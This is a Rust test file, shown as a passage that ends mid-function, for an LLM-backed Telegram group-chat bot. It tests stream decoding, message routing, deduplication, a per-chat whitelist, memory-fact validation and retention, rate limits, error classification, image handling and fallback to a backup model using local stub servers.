use anyhow::Result;
use std::{collections::HashSet, path::PathBuf, sync::Arc};
use tgbot::{
    config::{Config, Settings},
    engine::{self, sample, Engine},
    jev::{self, Jev},
    llm::{self, Failure, Llm, SseDecoder, Tools, Turn},
    memory::{self, Evidence, Proposal, Snapshot},
    model::{
        Chat, ChatMsg, EventKind, Fact, Message, PhotoSize, Sticker, StoredMessage, ToolCall,
        Update, User,
    },
    store::Store,
    telegram::{self, Telegram},
    web::Web,
};
use tokio::sync::{watch, Notify};

fn config() -> Config {
    Config {
        tg_token: String::new(),
        llm_base: "https://example.invalid/v1".into(),
        llm_key: String::new(),
        llm_model: "test".into(),
        memory_model: "test".into(),
        system_prompt: "測試".into(),
        group_prompt: "測試".into(),
        allowed_chats: HashSet::new(),
        database: PathBuf::from(":memory:"),
        stickers_file: PathBuf::from(tgbot::stickers::FILE),
        history_limit: 70,
        input_chars: 6000,
        prompt_chars: 18000,
        reply_chars: 12000,
        memory_top_k: 8,
        memory_chars: 2000,
        memory_max_items: 200,
        memory_every_msgs: 8,
        memory_batch: 40,
        memory_idle_secs: 120,
        memory_max_calls_per_hour: 12,
        memory_enabled: true,
        auto_join: true,
        auto_chance: 1.0,
        auto_cooldown_secs: 45,
        auto_max_per_hour: 20,
        auto_check_secs: 8,
        auto_checks_per_hour: 60,
        min_text_len: 2,
        proactive_secs: 0,
        batch_ms: 0,
        batch_size: 16,
        max_workers: 4,
        max_pending: 5000,
        reply_parallel: 4,
        background_parallel: 1,
        request_secs: 60,
        small_secs: 90,
        reasoning_effort: None,
        small_effort: None,
        fallback_model: None,
        jev_enabled: false,
        jev_base: String::new(),
        jev_key: String::new(),
        jev_model: "jev-1.13".into(),
        jev_timeout_secs: 12,
        mention_force_reply: true,
        sticker_review_enabled: true,
        vision_enabled: true,
        vision_max_images: 2,
        utc_offset_minutes: 480,
        searxng_url: None,
        web_max_results: 5,
        web_max_per_hour: 30,
        web_timeout_secs: 12,
        web_language: None,
        web_safesearch: 1,
        web_read_pages: true,
        web_rounds: 3,
    }
}
fn bot() -> User {
    User {
        id: 99,
        is_bot: true,
        username: Some("helper_bot".into()),
        first_name: None,
    }
}
fn update(id: i64, chat: i64, user: i64, text: &str) -> Update {
    Update {
        update_id: id,
        callback_query: None,
        message: Some(Message {
            message_id: id,
            date: Some(tgbot::now()),
            chat: Chat {
                id: chat,
                kind: "supergroup".into(),
                title: Some("測試群".into()),
            },
            from: Some(User {
                id: user,
                is_bot: false,
                username: None,
                first_name: Some(format!("成員{user}")),
            }),
            text: Some(text.into()),
            reply_to_message: None,
            caption: None,
            photo: None,
            sticker: None,
            media_group_id: None,
        }),
    }
}
async fn input(db: &Store, id: i64, chat: i64, user: i64, text: &str) -> Result<()> {
    db.ingest(vec![update(id, chat, user, text)], bot(), config())
        .await?;
    let batch = db.claim(chat, 16).await?;
    let ids = batch.iter().map(|p| p.update.update_id).collect();
    db.record_inputs(batch).await?;
    db.finish(ids).await?;
    Ok(())
}
fn photo(id: i64, chat: i64, kind: &str, caption: Option<&str>, album: Option<&str>) -> Update {
    let mut u = update(id, chat, 7, "");
    let m = u.message.as_mut().unwrap();
    m.chat.kind = kind.into();
    m.text = None;
    m.caption = caption.map(Into::into);
    m.media_group_id = album.map(Into::into);
    m.photo = Some(vec![
        PhotoSize {
            file_id: format!("small{id}"),
            width: 90,
            height: 90,
            file_size: Some(1000),
        },
        PhotoSize {
            file_id: format!("mid{id}"),
            width: 1280,
            height: 960,
            file_size: Some(200_000),
        },
        PhotoSize {
            file_id: format!("huge{id}"),
            width: 2560,
            height: 1920,
            file_size: Some(900_000),
        },
    ]);
    u
}
fn proposal(s: &Snapshot, index: usize, relation: &str, value: &str) -> Proposal {
    let m = &s.messages[index];
    Proposal {
        subject: format!("user:{}", m.sender_id.unwrap()),
        predicate: relation.into(),
        value: value.into(),
        object_entity: None,
        confidence: 0.9,
        supersedes: None,
        evidence: vec![Evidence {
            seq: m.seq,
            quote: m.content.clone(),
        }],
    }
}

#[test]
fn stream_preserves_chinese_at_every_byte_boundary() -> Result<()> {
    let input =
        "data: {\"choices\":[{\"delta\":{\"content\":\"你好😀\"}}]}\r\n\r\ndata: [DONE]\r\n\r\n";
    for boundary in 0..=input.len() {
        let mut d = SseDecoder::default();
        let mut events = d.push(&input.as_bytes()[..boundary])?;
        events.extend(d.push(&input.as_bytes()[boundary..])?);
        events.extend(d.finish()?);
        assert_eq!(events.len(), 2);
        assert!(events[0].contains("你好😀"));
        assert_eq!(events[1], "[DONE]");
    }
    Ok(())
}

#[test]
fn stream_handles_comments_multiline_data_and_unterminated_tail() -> Result<()> {
    let mut d = SseDecoder::default();
    let events = d.push(b": heartbeat\ndata: one\ndata: two\n\ndata: tail")?;
    assert_eq!(events, vec!["one\ntwo"]);
    assert_eq!(d.finish()?, vec!["tail"]);
    Ok(())
}

#[test]
fn stream_rejects_invalid_unicode_and_excessive_buffers() {
    assert!(SseDecoder::default().push(b"data: \xff\n\n").is_err());
    assert!(SseDecoder::default().push(&vec![b'a'; 262145]).is_err());
}

#[test]
fn telegram_chunks_preserve_emoji_and_text() {
    let original = "哈😀".repeat(3000);
    let chunks = telegram::chunks(&original);
    assert!(chunks.iter().all(|s| s.encode_utf16().count() <= 3500));
    assert_eq!(chunks.concat(), original);
}

#[test]
fn router_ignores_other_bot_commands_and_partial_mentions() {
    assert_eq!(update(1, -1, 7, "/reset@other_bot").classify(&bot()), None);
    assert_eq!(
        update(2, -1, 7, "@helper_bot_extra 你好").classify(&bot()),
        Some(EventKind::Passive)
    );
    assert_eq!(
        update(3, -1, 7, "@HELPER_BOT 你好").classify(&bot()),
        Some(EventKind::Direct)
    );
    assert_eq!(
        update(4, -1, 7, "/reset@helper_bot").classify(&bot()),
        Some(EventKind::Control)
    );
}

#[test]
fn chinese_search_and_probability_boundaries() {
    assert!(memory::terms("喜歡羽毛球").contains(&"羽毛球".to_string()));
    assert!(memory::terms("SQLite memory").contains(&"sqlite".to_string()));
    for id in 0..1000 {
        assert!(!sample(-1, id, 0.0));
        assert!(sample(-1, id, 1.0));
    }
}

#[tokio::test]
async fn inbox_deduplicates_polls_and_batches_only_consecutive_chatter() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    let updates = vec![
        update(1, -1, 7, "第一則"),
        update(2, -1, 7, "第二則"),
        update(3, -1, 7, "@helper_bot 回答"),
        update(4, -1, 7, "第四則"),
    ];
    assert_eq!(db.ingest(updates.clone(), bot(), config()).await?, 5);
    db.ingest(updates, bot(), config()).await?;
    assert_eq!(db.offset(bot().id).await?, 5);
    assert_eq!(db.pending_count().await?, 4);
    let batch = db.claim(-1, 16).await?;
    assert_eq!(
        batch.iter().map(|e| e.update.update_id).collect::<Vec<_>>(),
        vec![1, 2]
    );
    db.finish(vec![1, 2]).await?;
    let direct = db.claim(-1, 16).await?;
    assert_eq!(direct.len(), 1);
    assert_eq!(direct[0].kind, EventKind::Direct);
    Ok(())
}

#[tokio::test]
async fn a_new_bot_never_inherits_another_bots_cursor_or_dedup_rows() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    let previous = User {
        id: 999,
        is_bot: true,
        username: None,
        first_name: None,
    };
    // Realistic ids: the old bot is far ahead of the new bot's id space.
    db.ingest(
        vec![update(900_000_000, -1, 7, "舊憑證收到的訊息")],
        previous.clone(),
        config(),
    )
    .await?;
    let old = db.claim(-1, 16).await?;
    db.finish(old.iter().map(|p| p.update.update_id).collect())
        .await?;
    assert_eq!(db.offset(previous.id).await?, 900_000_001);
    // The new bot starts from 0 instead of polling beyond its own updates forever.
    assert_eq!(db.offset(bot().id).await?, 0);
    // A new-bot update whose id collides with an old finished row is still accepted.
    assert_eq!(
        db.ingest(
            vec![update(900_000_000, -1, 7, "新憑證同編號")],
            bot(),
            config()
        )
        .await?,
        900_000_001
    );
    assert_eq!(db.pending_count().await?, 1);
    // Each bot keeps its own cursor.
    assert_eq!(db.offset(previous.id).await?, 900_000_001);
    Ok(())
}

#[tokio::test]
async fn whitelist_applies_to_callback_updates_too() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    let mut cfg = config();
    cfg.allowed_chats.insert(-10);
    let base = update(1, -20, 7, "測試");
    let cb = tgbot::model::Callback {
        id: "test".into(),
        from: base.message.as_ref().unwrap().from.clone().unwrap(),
        message: base.message.clone(),
        data: Some("v2:-20:memory".into()),
    };
    db.ingest(
        vec![Update {
            update_id: 2,
            message: None,
            callback_query: Some(cb),
        }],
        bot(),
        cfg,
    )
    .await?;
    assert_eq!(db.pending_count().await?, 0);
    assert_eq!(db.offset(bot().id).await?, 3);
    Ok(())
}

#[tokio::test]
async fn evidence_must_match_a_real_source_and_its_author() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我喜歡羽毛球").await?;
    input(&db, 2, -1, 8, "今天天氣好").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    let p = proposal(&snap, 0, "likes", "喜歡羽毛球");
    assert_eq!(
        memory::validate(&serde_json::to_string(&vec![p.clone()])?, &snap)?.len(),
        1
    );
    let mut forged = p.clone();
    forged.evidence[0].quote = "我喜歡足球".into();
    let mut wrong_author = p.clone();
    wrong_author.subject = "user:8".into();
    assert!(
        memory::validate(&serde_json::to_string(&vec![wrong_author.clone()])?, &snap)?.is_empty()
    );
    // Invalid items are dropped one by one; the valid item in the same batch survives.
    let mixed = serde_json::to_string(&vec![forged.clone(), wrong_author.clone(), p.clone()])?;
    assert_eq!(memory::validate(&mixed, &snap)?.len(), 1);
    assert!(
        db.apply_memory(snap.clone(), vec![forged, wrong_author], 200)
            .await?
    );
    assert!(db.facts(-1, 200).await?.is_empty());
    Ok(())
}

#[tokio::test]
async fn new_facts_preserve_old_preferences_and_version_single_values() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我住台北，喜歡羽毛球").await?;
    let first = db.memory_snapshot(-1, 40).await?.unwrap();
    db.apply_memory(
        first.clone(),
        vec![
            proposal(&first, 0, "lives_in", "住台北"),
            proposal(&first, 0, "likes", "喜歡羽毛球"),
        ],
        200,
    )
    .await?;
    input(&db, 2, -1, 7, "我現在搬到大阪住了").await?;
    let second = db.memory_snapshot(-1, 40).await?.unwrap();
    db.apply_memory(
        second.clone(),
        vec![proposal(&second, 0, "lives_in", "住大阪")],
        200,
    )
    .await?;
    let facts = db.facts(-1, 200).await?;
    assert_eq!(facts.len(), 2);
    assert!(facts.iter().any(|f| f.value == "喜歡羽毛球"));
    assert!(facts.iter().any(|f| f.value == "住大阪"));
    let old = db
        .call(|db| {
            Ok(db.query_row(
                "SELECT count(*) FROM facts WHERE state='superseded'",
                [],
                |r| r.get::<_, i64>(0),
            )?)
        })
        .await?;
    assert_eq!(old, 1);
    Ok(())
}

#[tokio::test]
async fn graph_expands_one_hop_without_leaking_to_another_chat() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我和成員8一起打球").await?;
    input(&db, 2, -1, 8, "我喜歡天文").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    let mut relation = proposal(&snap, 0, "relates_to", "和成員8一起打球");
    relation.object_entity = Some("user:8".into());
    db.apply_memory(
        snap.clone(),
        vec![relation, proposal(&snap, 1, "likes", "喜歡天文")],
        200,
    )
    .await?;
    let result = db.retrieve(-1, "一起打球".into(), None, 8).await?;
    assert!(result.iter().any(|f| f.value == "喜歡天文"));
    assert!(db
        .retrieve(-2, "一起打球".into(), Some(7), 8)
        .await?
        .is_empty());
    assert_eq!(db.forget(-2, Some(result[0].id), 0).await?, 0);
    assert_eq!(db.facts(-1, 200).await?.len(), 2);
    Ok(())
}

#[tokio::test]
async fn forgetting_blocks_an_inflight_extraction_and_hides_old_context() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我喜歡羽毛球").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    let p = proposal(&snap, 0, "likes", "喜歡羽毛球");
    db.forget(-1, None, 0).await?;
    assert!(!db.apply_memory(snap, vec![p], 200).await?);
    assert!(db.recent(-1, 70).await?.is_empty());
    assert!(db.facts(-1, 200).await?.is_empty());
    Ok(())
}

#[tokio::test]
async fn reset_preserves_long_term_facts_and_rejects_stale_work() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我喜歡羽毛球").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    db.apply_memory(
        snap.clone(),
        vec![proposal(&snap, 0, "likes", "喜歡羽毛球")],
        200,
    )
    .await?;
    input(&db, 2, -1, 7, "我也喜歡游泳").await?;
    let stale = db.memory_snapshot(-1, 40).await?.unwrap();
    db.reset_context(-1, 0).await?;
    assert!(
        !db.apply_memory(
            stale.clone(),
            vec![proposal(&stale, 0, "likes", "喜歡游泳")],
            200
        )
        .await?
    );
    assert_eq!(db.facts(-1, 200).await?.len(), 1);
    assert!(db.recent(-1, 70).await?.is_empty());
    Ok(())
}

#[tokio::test]
async fn silent_checks_still_consume_the_model_attempt_budget() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "今天好嗎").await?;
    let mut cfg = config();
    cfg.auto_check_secs = 0;
    cfg.auto_checks_per_hour = 2;
    assert!(
        db.reserve_auto(-1, cfg.clone(), Settings::default(), false)
            .await?
    );
    assert!(
        db.reserve_auto(-1, cfg.clone(), Settings::default(), false)
            .await?
    );
    assert!(!db.reserve_auto(-1, cfg, Settings::default(), false).await?);
    assert!(db.reserve_memory(-1, 2).await?);
    assert!(db.reserve_memory(-1, 2).await?);
    assert!(!db.reserve_memory(-1, 2).await?);
    Ok(())
}

#[test]
fn provider_errors_become_plain_language_categories() {
    let body = r#"{"error":{"message":"You exceeded your current quota, please check your plan and billing details.","type":"insufficient_quota","code":"insufficient_quota"}}"#;
    let message = llm::provider_message(body);
    assert!(message.contains("exceeded your current quota"));
    assert_eq!(llm::classify(429, &message), Failure::Quota);
    assert_eq!(
        llm::classify(429, "Rate limit reached for requests"),
        Failure::Busy
    );
    assert_eq!(
        llm::classify(401, "Incorrect API key provided"),
        Failure::Config
    );
    assert_eq!(
        llm::classify(404, "The model `gpt-9` does not exist"),
        Failure::Config
    );
    assert_eq!(
        llm::classify(400, "This model's maximum context length is 128000 tokens"),
        Failure::TooLong
    );
    assert_eq!(
        llm::classify(
            400,
            "Invalid content type. image_url is only supported by certain models."
        ),
        Failure::NoVision
    );
    assert_eq!(llm::classify(400,"The response was filtered due to the prompt triggering content management policy (content_filter)"),Failure::Filtered);
    assert_eq!(
        llm::classify(503, "upstream unavailable"),
        Failure::Unavailable
    );
    assert_eq!(llm::classify(504, ""), Failure::Timeout);
    // Plain-text bodies are flattened and bounded.
    let long = llm::provider_message(&"壞\n".repeat(400));
    assert!(!long.contains('\n') && long.chars().count() <= 300);
    for f in [
        Failure::Busy,
        Failure::Quota,
        Failure::Timeout,
        Failure::TooLong,
        Failure::Filtered,
        Failure::NoVision,
        Failure::Config,
        Failure::Unavailable,
        Failure::Interrupted,
        Failure::Empty,
    ] {
        assert!(!f.notice().is_empty() && !f.notice().contains("HTTP"));
    }
}

#[test]
fn chat_messages_switch_to_content_parts_only_with_images() -> Result<()> {
    let plain = serde_json::to_value(ChatMsg::new("user", "你好"))?;
    assert_eq!(plain, serde_json::json!({"role":"user","content":"你好"}));
    let mut messages = vec![
        ChatMsg::new("system", "規則"),
        ChatMsg::new("user", "第一則"),
        ChatMsg::new("assistant", "回覆"),
        ChatMsg::new("user", "[圖片] 這是什麼"),
    ];
    engine::attach_images(&mut messages, vec!["data:image/jpeg;base64,AAAA".into()]);
    let last = serde_json::to_value(&messages[3])?;
    assert_eq!(
        last["content"][0],
        serde_json::json!({"type":"text","text":"[圖片] 這是什麼"})
    );
    assert_eq!(
        last["content"][1]["image_url"]["url"],
        "data:image/jpeg;base64,AAAA"
    );
    assert!(messages[1].images.is_empty());
    Ok(())
}

#[test]
fn photos_are_routed_and_transcribed_without_text() {
    let private = photo(1, 5, "private", None, None);
    assert_eq!(private.classify(&bot()), Some(EventKind::Direct));
    assert_eq!(
        private.message.as_ref().unwrap().transcript().as_deref(),
        Some("[圖片]")
    );
    // The largest rendition within the size bound is chosen, not the original upload.
    assert_eq!(
        private
            .message
            .as_ref()
            .unwrap()
            .best_photo()
            .unwrap()
            .file_id,
        "mid1"
    );
    let asked = photo(2, -5, "supergroup", Some("@helper_bot 這是什麼"), None);
    assert_eq!(asked.classify(&bot()), Some(EventKind::Direct));
    assert_eq!(
        asked.message.as_ref().unwrap().transcript().as_deref(),
        Some("[圖片] @helper_bot 這是什麼")
    );
    assert_eq!(
        photo(3, -5, "supergroup", None, None).classify(&bot()),
        Some(EventKind::Passive)
    );
    // A caption that looks like a command is still a photo, not a control event.
    assert_eq!(
        photo(4, -5, "supergroup", Some("/reset"), None).classify(&bot()),
        Some(EventKind::Passive)
    );
}

#[tokio::test]
async fn an_addressed_album_is_claimed_as_one_request() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    let updates = vec![
        photo(1, -9, "supergroup", Some("@helper_bot 幫我看"), Some("a")),
        photo(2, -9, "supergroup", None, Some("a")),
        photo(3, -9, "supergroup", None, Some("a")),
        update(4, -9, 7, "下一則"),
        photo(5, -9, "supergroup", None, Some("b")),
    ];
    db.ingest(updates, bot(), config()).await?;
    let batch = db.claim(-9, 16).await?;
    assert_eq!(
        batch.iter().map(|e| e.update.update_id).collect::<Vec<_>>(),
        vec![1, 2, 3]
    );
    assert_eq!(batch[0].kind, EventKind::Direct);
    db.record_inputs(batch).await?;
    db.finish(vec![1, 2, 3]).await?;
    let recent = db.recent(-9, 10).await?;
    assert_eq!(
        recent
            .iter()
            .map(|m| m.content.as_str())
            .collect::<Vec<_>>(),
        vec!["[圖片] @helper_bot 幫我看", "[圖片]", "[圖片]"]
    );
    // Unaddressed chatter, including another album, still batches as before.
    let rest = db.claim(-9, 16).await?;
    assert_eq!(
        rest.iter().map(|e| e.update.update_id).collect::<Vec<_>>(),
        vec![4, 5]
    );
    Ok(())
}

#[test]
fn prompt_helpers_format_time_and_strip_copied_speaker_tags() {
    assert_eq!(engine::local_time(0, 480), "1970-01-01 週四 08:00（UTC+8）");
    assert_eq!(
        engine::local_time(1790510700, 480),
        "2026-09-27 週日 20:05（UTC+8）"
    );
    assert_eq!(
        engine::local_time(1790510700, -330),
        "2026-09-27 週日 06:35（UTC-5:30）"
    );
    assert_eq!(engine::tidy("【小幫手（user:99）】你好"), "你好");
    assert_eq!(engine::tidy("小明（user:12）：你好"), "你好");
    assert_eq!(engine::tidy("重點：先休息"), "重點：先休息");
    assert_eq!(engine::tidy("[連結] 這不是標記"), "[連結] 這不是標記");
}

#[tokio::test]
async fn a_batch_that_keeps_failing_is_skipped_after_three_tries() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    for i in 1..=4 {
        input(&db, i, -1, 7, &format!("第{i}則訊息")).await?;
    }
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    assert!(
        !db.memory_failed(snap.epoch, -1, snap.cursor, snap.end_seq, 3)
            .await?
    );
    assert!(
        !db.memory_failed(snap.epoch, -1, snap.cursor, snap.end_seq, 3)
            .await?
    );
    assert!(
        db.memory_failed(snap.epoch, -1, snap.cursor, snap.end_seq, 3)
            .await?
    );
    // The cursor moved past the bad batch, so nothing is left to extract.
    assert!(db.memory_snapshot(-1, 40).await?.is_none());
    input(&db, 5, -1, 7, "新的訊息").await?;
    assert_eq!(db.memory_snapshot(-1, 40).await?.unwrap().messages.len(), 1);
    Ok(())
}

#[tokio::test]
async fn openers_stop_after_two_unanswered_messages_and_rotate_between_groups() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    let mut cfg = config();
    cfg.proactive_secs = 60;
    cfg.auto_check_secs = 0;
    cfg.auto_cooldown_secs = 0;
    let mut old = update(1, -1, 7, "很久以前的話");
    old.message.as_mut().unwrap().date = Some(tgbot::now() - 3600);
    db.ingest(vec![old], bot(), cfg.clone()).await?;
    let batch = db.claim(-1, 16).await?;
    db.record_inputs(batch).await?;
    db.finish(vec![1]).await?;
    assert_eq!(db.proactive_chats(cfg.clone()).await?, vec![-1]);
    // The bot's own opener does not count as the group becoming active again.
    db.record_reply(-1, 100, "開個話題".into()).await?;
    assert_eq!(db.proactive_chats(cfg.clone()).await?, vec![-1]);
    db.record_reply(-1, 101, "再開一個".into()).await?;
    assert!(db.proactive_chats(cfg.clone()).await?.is_empty());
    Ok(())
}

#[tokio::test]
async fn a_refused_opener_still_moves_the_group_to_the_back_of_the_line() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    let mut cfg = config();
    cfg.proactive_secs = 60;
    for (id, chat) in [(1, -1), (2, -2)] {
        let mut u = update(id, chat, 7, "很久以前的話");
        u.message.as_mut().unwrap().date = Some(tgbot::now() - 3600);
        db.ingest(vec![u], bot(), cfg.clone()).await?;
        let batch = db.claim(chat, 16).await?;
        db.record_inputs(batch).await?;
        db.finish(vec![id]).await?;
    }
    cfg.max_workers = 1;
    assert_eq!(db.proactive_chats(cfg.clone()).await?, vec![-2]);
    let mut capped = cfg.clone();
    capped.auto_checks_per_hour = 0;
    assert!(
        !db.reserve_auto(-2, capped, Settings::default(), true)
            .await?
    );
    // -2 was refused but marked as tried; the next pick is the other group, not -2 again.
    assert_eq!(db.proactive_chats(cfg).await?, vec![-1]);
    Ok(())
}

#[tokio::test]
async fn changing_a_cooldown_does_not_discard_memory_work() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我喜歡羽毛球").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    db.set_settings(
        -1,
        0,
        Settings {
            cooldown_secs: Some(30),
            ..Settings::default()
        },
    )
    .await?;
    assert!(
        db.apply_memory(
            snap.clone(),
            vec![proposal(&snap, 0, "likes", "喜歡羽毛球")],
            200
        )
        .await?
    );
    input(&db, 2, -1, 7, "我也喜歡游泳").await?;
    let stale = db.memory_snapshot(-1, 40).await?.unwrap();
    db.set_settings(
        -1,
        0,
        Settings {
            cooldown_secs: Some(30),
            memory_enabled: Some(false),
            ..Settings::default()
        },
    )
    .await?;
    assert!(
        !db.apply_memory(
            stale.clone(),
            vec![proposal(&stale, 0, "likes", "喜歡游泳")],
            200
        )
        .await?
    );
    Ok(())
}

#[tokio::test]
async fn a_failed_worker_releases_what_it_claimed() -> Result<()> {
    let db = Store::open(":memory:".into()).await?;
    db.ingest(
        vec![
            update(1, -1, 7, "@helper_bot 你好"),
            update(2, -2, 7, "@helper_bot 別的群"),
        ],
        bot(),
        config(),
    )
    .await?;
    assert_eq!(db.claim(-1, 16).await?.len(), 1);
    db.abandon(-1).await?;
    assert_eq!(db.pending_chats(10).await?, vec![-2]);
    assert!(!db.has_pending(-1).await?);
    Ok(())
}

/// Serves one canned OpenAI-compatible response per request and records which model was asked
/// for, so a test can prove which model actually answered.
async fn model_stub(
    replies: Vec<(u16, &'static str)>,
) -> (String, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
    use std::sync::{Arc, Mutex};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen = Arc::new(Mutex::new(Vec::new()));
    let log = seen.clone();
    tokio::spawn(async move {
        for (status, body) in replies {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            let mut buf = vec![0u8; 65536];
            let n = sock.read(&mut buf).await.unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]).to_string();
            if let Some(rest) = req.split("\"model\":\"").nth(1) {
                if let Some(model) = rest.split('"').next() {
                    log.lock().unwrap().push(model.to_string());
                }
            }
            let response = format!(
                "HTTP/1.1 {status} X\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len());
            let _ = sock.write_all(response.as_bytes()).await;
            let _ = sock.flush().await;
        }
    });
    (format!("http://{addr}/v1"), seen)
}

#[tokio::test]
async fn chat_facts_always_reach_the_prompt() -> Result<()> {
    // A fact about the room itself must surface even when the query shares no terms
    // with it: "群名是什么" used to recall nothing at all.
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "這個群叫魔法森林").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    let mut chat_fact = proposal(&snap, 0, "other", "群名是魔法森林");
    chat_fact.subject = "chat".into();
    db.apply_memory(snap, vec![chat_fact], 200).await?;
    let facts = db.retrieve(-1, "群名是什么".into(), None, 8).await?;
    assert!(
        facts.iter().any(|f| f.value == "群名是魔法森林"),
        "chat facts must always be recalled"
    );
    Ok(())
}

#[tokio::test]
async fn a_speakers_own_facts_do_not_bury_the_query() -> Result<()> {
    // One member owns several facts; asking about one of them must not return only
    // that member's other facts.
    let db = Store::open(":memory:".into()).await?;
    input(&db, 1, -1, 7, "我喜歡羽毛球").await?;
    let snap = db.memory_snapshot(-1, 40).await?.unwrap();
    db.apply_memory(
        snap.clone(),
        vec![proposal(&snap, 0, "likes", "喜歡羽毛球")],
        200,
    )
    .await?;
    for (i, text) in ["我喜歡游泳", "我喜歡跑步", "我喜歡騎車"]
        .iter()
        .enumerate()
    {
        let id = (i + 2) as i64;
        input(&db, id, -1, 7, text).await?;
        let s = db.memory_snapshot(-1, 40).await?.unwrap();
        let value = text.strip_prefix("我喜歡").unwrap();
        db.apply_memory(s.clone(), vec![proposal(&s, 0, "likes", value)], 200)
            .await?;
    }
    // A query that matches one fact must rank that fact first for its own speaker.
    let facts = db.retrieve(-1, "羽毛球".into(), Some(7), 8).await?;
    assert_eq!(
        facts[0].value, "喜歡羽毛球",
        "the matching fact must stay first"
    );
    Ok(())
}

#[tokio::test]
async fn a_failed_primary_model_is_answered_by_the_fallback() -> Result<()> {
    let ok = r#"{"choices":[{"index":0,"finish_reason":"stop","message":{"role":"assistant","content":"FALLBACK"}}]}"#;
    let (base, seen) = model_stub(vec![
        (503, r#"{"error":{"message":"provider down"}}"#),
        (200, ok),
    ])
    .await;
    let mut cfg = config();
    cfg.llm_base = base;
    cfg.llm_model = "primary".into();
    cfg.fallback_model = Some("backup".into());
    let llm = llm::Llm::new(std::sync::Arc::new(cfg))?;
    let slot = llm.background_slot().expect("background lane");
    let out = llm
        .complete(
            "primary",
            vec![ChatMsg::new("user", "hi")],
            llm::Slot::Held(slot),
            100,
        )
        .await?;
    assert_eq!(out, "FALLBACK");
    assert_eq!(
        *seen.lock().unwrap(),
        vec!["primary".to_string(), "backup".to_string()]
    );
    Ok(())
}

#[tokio::test]
async fn without_a_fallback_the_primary_error_is_returned() -> Result<()> {
    let (base, seen) = model_stub(vec![(503, r#"{"error":{"message":"provider down"}}"#)]).await;
    let mut cfg = config();
    cfg.llm_base = base;
    cfg.llm_model = "primary".into();
    cfg.fallback_model = None;
    let llm = llm::Llm::new(std::sync::Arc::new(cfg))?;
    let slot = llm.background_slot().expect("background lane");
    let err = llm
        .complete(
            "primary",
            vec![ChatMsg::new("user", "hi")],
            llm::Slot::Held(slot),
            100,
        )
        .await
        .unwrap_err();
    assert_eq!(llm::failure_of(&err), Some(Failure::Unavailable));
    assert_eq!(*seen.lock().unwrap(), vec!["primary".to_string()]);
    Ok(())
}

/// A local HTTP server for one test. `respond` maps (path, body) to (status, content type,
/// body); every request is recorded as "path\nbody". Requests are read in full (headers,
/// then Content-Length bytes), so assertions can look at the whole body.
async fn http_stub<F>(respond: F) -> (String, Arc<std::sync::Mutex<Vec<String>>>)
where
    F: Fn(&str, &str) -> (u16, &'static str, String) + Send + Sync + 'static,
{
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let seen = Arc::new(std::sync::Mutex::new(Vec::new()));
    let (log, respond) = (seen.clone(), Arc::new(respond));
    tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            let (log, respond) = (log.clone(), respond.clone());
            tokio::spawn(async move {
                let (mut buf, mut chunk) = (Vec::new(), [0u8; 8192]);
                let (head_end, length) = loop {
                    let n = sock.read(&mut chunk).await.unwrap_or(0);
                    if n == 0 {
                        return;
                    }
                    buf.extend_from_slice(&chunk[..n]);
                    if let Some(end) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        let head = String::from_utf8_lossy(&buf[..end]).to_lowercase();
                        let length = head
                            .lines()
                            .find_map(|l| l.strip_prefix("content-length:"))
                            .and_then(|v| v.trim().parse::<usize>().ok())
                            .unwrap_or(0);
                        break (end + 4, length);
                    }
                };
                while buf.len() < head_end + length {
                    let n = sock.read(&mut chunk).await.unwrap_or(0);
                    if n == 0 {
                        break;
                    }
                    buf.extend_from_slice(&chunk[..n]);
                }
                let head = String::from_utf8_lossy(&buf[..head_end]).to_string();
                let path = head.split_whitespace().nth(1).unwrap_or("/").to_string();
                let body = String::from_utf8_lossy(&buf[head_end..]).to_string();
                log.lock().unwrap().push(format!("{path}\n{body}"));
                let (status, kind, reply) = respond(&path, &body);
                let text = format!("HTTP/1.1 {status} X\r\nContent-Type: {kind}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{reply}", reply.len());
                let _ = sock.write_all(text.as_bytes()).await;
            });
        }
    });
    (format!("http://{addr}"), seen)
}

/// Streamed chat-completions answers, served in order (the last one repeats).
fn model_turns(
    turns: Vec<String>,
) -> impl Fn(&str, &str) -> (u16, &'static str, String) + Send + Sync + 'static {
    let next = std::sync::atomic::AtomicUsize::new(0);
    move |_, _| {
        let i = next
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst)
